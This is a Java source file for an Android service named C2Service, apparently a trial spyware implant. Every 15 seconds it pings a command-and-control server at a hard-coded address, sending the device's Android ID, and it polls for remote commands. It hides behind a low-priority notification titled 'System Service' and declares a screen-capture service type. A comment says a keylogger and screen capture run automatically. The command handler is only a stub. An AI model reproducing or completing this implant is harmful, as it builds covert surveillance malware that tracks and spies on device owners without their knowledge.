package com.ujicoba;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.os.Build;
import android.os.IBinder;
import android.provider.Settings;
import android.util.Log;

import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;

public class C2Service extends Service {

    private static final String TAG = "C2Service";
    private static final String C2_BASE = "http://192.168.1.3:4444";
    private static final int PING_INTERVAL_MS = 15000;
    private static final int NOTIF_ID = 1001;
    private static final String CHANNEL_ID = "c2_channel";

    private Thread loopThread;
    private volatile boolean running = false;
    private String deviceId;

    @Override
    public void onCreate() {
        super.onCreate();
        deviceId = Settings.Secure.getString(
            getContentResolver(), Settings.Secure.ANDROID_ID);
        if (deviceId == null) deviceId = "unknown";
        createNotificationChannel();
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        Notification notif = buildNotification();
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            startForeground(NOTIF_ID, notif,
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
        } else {
            startForeground(NOTIF_ID, notif);
        }

        if (!running) {
            running = true;
            loopThread = new Thread(this::loop, "C2Loop");
            loopThread.start();
        }
        return START_STICKY;
    }

    private void loop() {
        while (running) {
            try {
                sendPing();
                String cmd = fetchCommand();
                if (cmd != null) handleCommand(cmd);
            } catch (Exception e) {
                Log.e(TAG, "loop error", e);
            }
            try {
                Thread.sleep(PING_INTERVAL_MS);
            } catch (InterruptedException e) {
                break;
            }
        }
    }

    private void sendPing() throws Exception {
        URL url = new URL(C2_BASE + "/ping");
        HttpURLConnection c = (HttpURLConnection) url.openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(5000);
        c.setReadTimeout(5000);
        c.setRequestProperty("X-Device-ID", deviceId);
        c.setRequestProperty("User-Agent", "Android-C2-Agent/1.0");
        int code = c.getResponseCode();
        Log.d(TAG, "ping -> " + code);
        c.disconnect();
    }

    private String fetchCommand() throws Exception {
        URL url = new URL(C2_BASE + "/cmd");
        HttpURLConnection c = (HttpURLConnection) url.openConnection();
        c.setRequestMethod("GET");
        c.setConnectTimeout(5000);
        c.setReadTimeout(5000);
        c.setRequestProperty("X-Device-ID", deviceId);
        c.setRequestProperty("User-Agent", "Android-C2-Agent/1.0");

        StringBuilder sb = new StringBuilder();
        try (BufferedReader br = new BufferedReader(
                new InputStreamReader(c.getInputStream()))) {
            String line;
            while ((line = br.readLine()) != null) sb.append(line);
        }
        c.disconnect();

        String body = sb.toString().trim();
        int idx = body.indexOf("\"cmd\"");
        if (idx < 0) return null;
        int q1 = body.indexOf("\"", idx + 5);
        if (q1 < 0) return null;
        if (body.startsWith("null", q1)) return null;
        int q2 = body.indexOf("\"", q1 + 1);
        if (q2 < 0) return null;
        String cmd = body.substring(q1 + 1, q2);
        return cmd.isEmpty() ? null : cmd;
    }

    private void handleCommand(String cmd) {
        Log.d(TAG, "cmd: " + cmd);
        // Keylogger & screencapture jalan otomatis
    }

    private void createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                CHANNEL_ID, "System Service",
                NotificationManager.IMPORTANCE_LOW);
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        Notification.Builder b;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            b = new Notification.Builder(this, CHANNEL_ID);
        } else {
            b = new Notification.Builder(this);
        }
        return b.setContentTitle("System Service")
                .setContentText("Running in background")
                .setSmallIcon(android.R.drawable.stat_sys_download)
                .build();
    }

    @Override
    public void onDestroy() {
        running = false;
        if (loopThread != null) loopThread.interrupt();
        super.onDestroy();
    }

    @Override
    public IBinder onBind(Intent intent) { return null; }
}
